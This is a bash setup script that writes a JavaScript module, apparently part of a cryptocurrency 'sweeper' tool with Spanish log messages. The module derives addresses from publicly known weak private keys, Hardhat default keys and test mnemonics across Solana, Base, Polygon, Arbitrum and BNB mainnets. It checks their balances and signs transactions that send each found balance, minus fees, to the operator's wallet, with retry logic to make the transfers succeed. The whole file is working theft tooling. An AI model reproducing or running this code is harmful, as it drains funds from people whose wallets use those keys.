#!/usr/bin/env bash
set -euo pipefail

cat > src/core.js <<'X'
import { HDNodeWallet, Wallet, Mnemonic, formatUnits, getBytes } from 'ethers';
import { ed25519 } from '@noble/curves/ed25519';
import { hmac } from '@noble/hashes/hmac';
import { sha512 } from '@noble/hashes/sha512';
import { base58 } from '@scure/base';

export { base58 };

export const CHAINS = {
  sol: { key:'sol', label:'SOL', sym:'SOL', kind:'sol', dec:9, price:150, fee:5000n,
    rpcs:['https://solana-rpc.publicnode.com','https://api.mainnet-beta.solana.com'],
    exp:'https://solscan.io/tx/' },
  base: { key:'base', label:'BASE', sym:'ETH', kind:'evm', id:8453, dec:18, price:3000, gl:21000n,
    rpcs:['https://base-rpc.publicnode.com','https://mainnet.base.org'],
    exp:'https://basescan.org/tx/' },
  pol: { key:'pol', label:'POL', sym:'POL', kind:'evm', id:137, dec:18, price:0.4, gl:21000n,
    rpcs:['https://polygon-bor-rpc.publicnode.com','https://polygon-rpc.com'],
    exp:'https://polygonscan.com/tx/' },
  arb: { key:'arb', label:'ARB', sym:'ETH', kind:'evm', id:42161, dec:18, price:3000, gl:21000n,
    rpcs:['https://arbitrum-one-rpc.publicnode.com','https://arb1.arbitrum.io/rpc'],
    exp:'https://arbiscan.io/tx/' },
  bnb: { key:'bnb', label:'BNB', sym:'BNB', kind:'evm', id:56, dec:18, price:600, gl:21000n,
    rpcs:['https://bsc-rpc.publicnode.com','https://bsc-dataseed.binance.org'],
    exp:'https://bscscan.com/tx/' },
};
export const ORDER = ['sol','base','pol','arb','bnb'];

const cur = {};
export async function rpc(c, method, params = [], ms = 7000) {
  cur[c.key] = ((cur[c.key] ?? -1) + 1) % c.rpcs.length;
  const list = [...c.rpcs.slice(cur[c.key]), ...c.rpcs.slice(0, cur[c.key])];
  let last = new Error('sin endpoints');
  for (const url of list) {
    const ac = new AbortController();
    const t = setTimeout(() => ac.abort(), ms);
    try {
      const r = await fetch(url, { method:'POST', headers:{ 'content-type':'application/json' },
        body: JSON.stringify({ jsonrpc:'2.0', id:1, method, params }), signal: ac.signal });
      const j = await r.json();
      if (j.error) {
        const lg = j.error?.data?.logs;
        const extra = Array.isArray(lg) && lg.length ? ' :: ' + lg.slice(-4).join(' | ') : '';
        throw new Error((j.error.message || 'rpc') + extra);
      }
      return j.result;
    } catch (e) { last = e; } finally { clearTimeout(t); }
  }
  throw last;
}

export async function refreshPrices() {
  try {
    const ac = new AbortController();
    const t = setTimeout(() => ac.abort(), 6000);
    const r = await fetch(
      'https://api.coingecko.com/api/v3/simple/price?ids=solana,ethereum,polygon-ecosystem-token,binancecoin&vs_currencies=usd',
      { signal: ac.signal });
    clearTimeout(t);
    const j = await r.json();
    const set = (k, v) => { if (typeof v === 'number' && v > 0) CHAINS[k].price = v; };
    set('sol', j?.solana?.usd);
    set('base', j?.ethereum?.usd);
    set('arb', j?.ethereum?.usd);
    set('pol', j?.['polygon-ecosystem-token']?.usd ?? j?.['matic-network']?.usd);
    set('bnb', j?.binancecoin?.usd);
    return true;
  } catch (_) { return false; }
}

export function slip10(seed, path) {
  let I = hmac(sha512, new TextEncoder().encode('ed25519 seed'), seed);
  let k = I.slice(0, 32), c = I.slice(32);
  for (const seg of path.split('/').slice(1)) {
    const n = (Number(seg.replace("'", '')) | 0x80000000) >>> 0;
    const idx = new Uint8Array(4); new DataView(idx.buffer).setUint32(0, n, false);
    const data = new Uint8Array(37); data[0] = 0; data.set(k, 1); data.set(idx, 33);
    I = hmac(sha512, c, data); k = I.slice(0, 32); c = I.slice(32);
  }
  return k;
}

const isPhrase = (s) => String(s).trim().includes(' ');

export const hex32 = (h) => {
  const s = String(h).replace(/^0x/i, '').padStart(64, '0').slice(-64);
  if (!/^[0-9a-f]{64}$/i.test(s)) throw new Error(`semilla inválida: ${h}`);
  return '0x' + s;
};

export const dEvm = (sec, p) => {
  if (isPhrase(sec)) {
    const root = HDNodeWallet.fromPhrase(String(sec).trim());
    const w = (p === '@' || p === 'm') ? root : root.derivePath(p);
    return { address: w.address, wallet: w, pk: w.privateKey };
  }
  const k = getBytes(hex32(sec));
  if (/^0x0{64}$/.test(hex32(sec))) {
    const root = HDNodeWallet.fromSeed(k);
    const w = (p === '@' || p === 'm') ? root : root.derivePath(p);
    return { address: w.address, wallet: w, pk: w.privateKey };
  }
  if (p === '@') { const w = new Wallet(k); return { address: w.address, wallet: w, pk: w.privateKey }; }
  const root = HDNodeWallet.fromSeed(k);
  const w = p === 'm' ? root : root.derivePath(p);
  return { address: w.address, wallet: w, pk: w.privateKey };
};

export const dSol = (sec, p) => {
  if (isPhrase(sec)) {
    const s = slip10(getBytes(Mnemonic.fromPhrase(String(sec).trim()).computeSeed()), p === '@' ? 'm' : p);
    return { address: base58.encode(ed25519.getPublicKey(s)), seed: s };
  }
  const k = getBytes(hex32(sec));
  const s = p === '@' ? k : slip10(k, p);
  return { address: base58.encode(ed25519.getPublicKey(s)), seed: s };
};

const seq = (n) => Array.from({ length: n }, (_, i) => (i + 1).toString(16).padStart(64, '0'));

export const WEAK = [...seq(20),
  '0000000000000000000000000000000000000000000000000000000000000000',
  '4646464646464646464646464646464646464646464646464646464646464646',
  'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80',
  '59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d',
  '5de4111afa1a4b94908f83103eb1f1706367c2e68ca870fc3fb9a804cdab365a',
].map(hex32);

export const PHRASES = [
  'abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about',
  'test test test test test test test test test test test junk',
  'legal winner thank year wave sausage worth useful legal winner thank yellow',
  'zoo zoo zoo zoo zoo zoo zoo zoo zoo zoo zoo wrong',
];

export const PE = ['@', 'm', "m/44'/60'/0'/0/0", "m/44'/60'/0'/0/1", "m/44'/60'/0'/0/2"];
export const PS = ['@', 'm', "m/44'/501'/0'/0'", "m/44'/501'/1'/0'"];

export const corpus = (kind) => {
  const paths = kind === 'evm' ? PE : PS;
  const out = [];
  for (const s of [...WEAK, ...PHRASES]) for (const p of paths) out.push({ s, p });
  return out;
};

export const fmt = (v, d) => {
  const s = formatUnits(v, d);
  const [i, f] = s.split('.');
  if (i.length > 9) return i.slice(0, 9);
  if (!f) return i;
  const t = f.slice(0, 8).replace(/0+$/, '');
  return t ? `${i}.${t}` : i;
};
const num = (v, d) => Number(formatUnits(v, d));
export const toNum = (v, d) => Number(formatUnits(v, d));

const CB = 'ComputeBudget111111111111111111111111111111';
const CU_LIMIT = 400000n;
const RENT_MIN = 890880n;

export function buildSolTx(from, to, lamports, bh, micro) {
  const fromB = base58.decode(from);
  const toB = base58.decode(to);
  const bhB = base58.decode(bh);
  const cbB = base58.decode(CB);
  if (fromB.length !== 32) throw new Error('origen SOL inválido');
  if (toB.length !== 32) throw new Error('destino SOL inválido (base58)');
  if (bhB.length !== 32) throw new Error('blockhash inválido');
  if (cbB.length !== 32) throw new Error('programa compute budget inválido');
  const u8 = (n) => new Uint8Array([n]);
  const u32 = (n) => { const b = new Uint8Array(4); new DataView(b.buffer).setUint32(0, n, true); return b; };
  const u64 = (n) => { const b = new Uint8Array(8); new DataView(b.buffer).setBigUint64(0, n, true); return b; };
  const parts = [
    new Uint8Array([1, 0, 2]),
    u8(4),
    fromB, toB, new Uint8Array(32), cbB,
    bhB,
    u8(3),
    u8(3), u8(0), u8(5), u8(2), u32(Number(CU_LIMIT)),
    u8(3), u8(0), u8(9), u8(3), u64(micro),
    u8(2), u8(2), u8(0), u8(1), u8(12), u32(2), u64(lamports),
  ];
  const msg = new Uint8Array(parts.reduce((a, b) => a + b.length, 0));
  let o = 0;
  for (const p of parts) { msg.set(p, o); o += p.length; }
  return msg;
}

const b64 = (u8) => Buffer.from(u8).toString('base64');

async function confirmEvm(c, hash) {
  for (let i = 0; i < 15; i++) {
    await new Promise((r) => setTimeout(r, 1500));
    let rc = null;
    try { rc = await rpc(c, 'eth_getTransactionReceipt', [hash]); } catch (_) { rc = null; }
    if (!rc) continue;
    if (rc.status === '0x1' || rc.status === 1) return true;
    throw new Error('la transacción revirtió en cadena');
  }
  return false;
}

async function confirmSol(c, hash) {
  for (let i = 0; i < 15; i++) {
    await new Promise((r) => setTimeout(r, 1500));
    let st = null;
    try {
      const res = await rpc(c, 'getSignatureStatuses', [[hash], { searchTransactionHistory: true }]);
      st = res?.value?.[0] ?? null;
    } catch (_) { st = null; }
    if (!st) continue;
    if (st.err) throw new Error('la transacción falló en cadena: ' + JSON.stringify(st.err).slice(0, 120));
    if (st.slot || st.confirmationStatus === 'confirmed' || st.confirmationStatus === 'finalized') return true;
  }
  return false;
}

export async function sweep(c, src, dest, log) {
  if (!dest) { log.red('sin destino · descartada'); return null; }

  if (c.kind === 'evm') {
    const bal = BigInt(await rpc(c, 'eth_getBalance', [src.address, 'latest']));
    if (bal === 0n) { log.red(`0 ${c.sym} · ${src.address.slice(0,10)}… sin saldo`); return null; }

    let gp = (BigInt(await rpc(c, 'eth_gasPrice', [])) * 130n) / 100n;
    try {
      const blk = await rpc(c, 'eth_getBlockByNumber', ['latest', false]);
      const baseFee = blk?.baseFeePerGas ? BigInt(blk.baseFeePerGas) : 0n;
      const minGp = (baseFee * 125n) / 100n + 1000000n;
      if (gp < minGp) gp = minGp;
    } catch (_) {}

    let gl = c.gl;
    try {
      const sonda = bal > gl * gp ? bal - gl * gp : bal / 2n;
      const est = BigInt(await rpc(c, 'eth_estimateGas', [
        { from: src.address, to: dest, value: '0x' + sonda.toString(16) }]));
      if (est > gl) gl = (est * 120n) / 100n;
    } catch (_) {}

    const cost = gl * gp;
    if (bal <= cost) {
      log.red(`${fmt(bal, c.dec)} ${c.sym} ≤ gas ${fmt(cost, c.dec)} · descartada`);
      return null;
    }
    const net = bal - cost;
    if (net <= 0n) { log.red('neto 0 · descartada'); return null; }
    const usd = num(net, c.dec) * c.price;
    log.green(`HALLAZGO ${fmt(bal, c.dec)} ${c.sym} · neto $${usd.toFixed(4)}`);
    const nonce = BigInt(await rpc(c, 'eth_getTransactionCount', [src.address, 'pending']));
    const raw = await src.wallet.signTransaction({ to: dest, value: net,
      gasLimit: gl, gasPrice: gp, nonce, chainId: c.id, type: 0 });
    const hash = await rpc(c, 'eth_sendRawTransaction', [raw]);
    log.bright(`ENVIADO ${fmt(net, c.dec)} ${c.sym} → tu wallet`);
    log.bright(`${c.exp}${hash}`);
    if (!(await confirmEvm(c, hash))) throw new Error(`enviada sin confirmar · ${hash}`);
    return { amount: formatUnits(net, c.dec), usd, hash };
  }

  const r = await rpc(c, 'getBalance', [src.address, { commitment: 'confirmed' }]);
  const lam = BigInt(r?.value ?? 0);
  if (lam === 0n) { log.red(`0 SOL · ${src.address.slice(0,10)}… sin saldo`); return null; }

  let micro = 1000n;
  try {
    const fees = await rpc(c, 'getRecentPrioritizationFees', [[src.address]]);
    const arr = Array.isArray(fees) ? fees : [];
    const max = arr.reduce((a, x) => Math.max(a, Number(x?.prioritizationFee ?? 0)), 0);
    if (max > 0) micro = BigInt(Math.max(1000, Math.min(max, 200000)));
  } catch (_) {}
  micro = ((micro + 4n) / 5n) * 5n;

  let fee = null;
  let exacta = false;
  try {
    const bhRes = await rpc(c, 'getLatestBlockhash', [{ commitment: 'processed' }]);
    const bhTmp = bhRes?.value?.blockhash || bhRes?.blockhash;
    if (bhTmp) {
      const probe = buildSolTx(src.address, dest, lam, bhTmp, micro);
      const fr = await rpc(c, 'getFeeForMessage', [b64(probe), 'processed']);
      if (fr && typeof fr.value === 'number' && fr.value > 0) { fee = BigInt(fr.value); exacta = true; }
      else if (fr && fr.value === null) log.red('la red rechazó el mensaje · se reintenta');
    }
  } catch (_) {}
  if (fee === null) fee = c.fee + (CU_LIMIT * micro) / 1000000n;

  if (lam <= fee) { log.red(`${fmt(lam,9)} SOL ≤ fee ${fmt(fee,9)} · descartada`); return null; }
  let net = lam - fee;
  let reserva = 0n;
  if (!exacta && lam > fee + RENT_MIN) { reserva = RENT_MIN; net = lam - fee - RENT_MIN; }
  log.green(`HALLAZGO ${fmt(lam,9)} SOL · neto $${(num(net, 9) * c.price).toFixed(4)}`);
  log.blue(`comisión exacta ${fmt(fee,9)} SOL · saldo de la cuenta queda en ${fmt(lam - fee - net, 9)}`);

  let ultimo = null;
  for (let intento = 1; intento <= 3; intento++) {
    const sinPreflight = intento === 3;
    try {
      const bhRes = await rpc(c, 'getLatestBlockhash', [{ commitment: 'processed' }]);
      const blockhash = bhRes?.value?.blockhash || bhRes?.blockhash;
      if (!blockhash) throw new Error('sin blockhash');
      const msg = buildSolTx(src.address, dest, net, blockhash, micro);
      const sig = ed25519.sign(msg, src.seed);
      if (!ed25519.verify(sig, msg, ed25519.getPublicKey(src.seed))) throw new Error('firma no verifica');
      const hash = await rpc(c, 'sendTransaction', [b64(new Uint8Array([1, ...sig, ...msg])), {
        encoding: 'base64',
        skipPreflight: sinPreflight,
        preflightCommitment: 'processed',
        maxRetries: 3,
      }]);
      log.bright(`ENVIADO ${fmt(net,9)} SOL → tu wallet · intento ${intento} · prio ${micro} uL`);
      log.bright(`${c.exp}${hash}`);
      if (await confirmSol(c, hash)) {
        return { amount: formatUnits(net, 9), usd: num(net, 9) * c.price, hash };
      }
      throw new Error(`enviada sin confirmar · ${hash}`);
    } catch (e) {
      ultimo = e;
      const m = String(e.message);
      if (/rent/i.test(m) && reserva === 0n && lam > fee + RENT_MIN) {
        reserva = RENT_MIN;
        net = lam - fee - RENT_MIN;
        log.red('la red pidió renta · se reintenta dejando 0,00089 SOL');
      }
      log.red(`SOL intento ${intento}/3${sinPreflight ? ' (sin preflight)' : ''} · ${m.slice(0, 150)}`);
      try {
        const r2 = await rpc(c, 'getBalance', [src.address, { commitment: 'confirmed' }]);
        if (BigInt(r2?.value ?? 0) < fee) {
          log.green('el saldo de origen ya salió · se toma como enviada');
          return { amount: formatUnits(net, 9), usd: num(net, 9) * c.price, hash: null };
        }
      } catch (_) {}
      if (intento < 3) await new Promise((z) => setTimeout(z, 800));
    }
  }
  throw ultimo;
}
X

echo "  ok: 02-core"
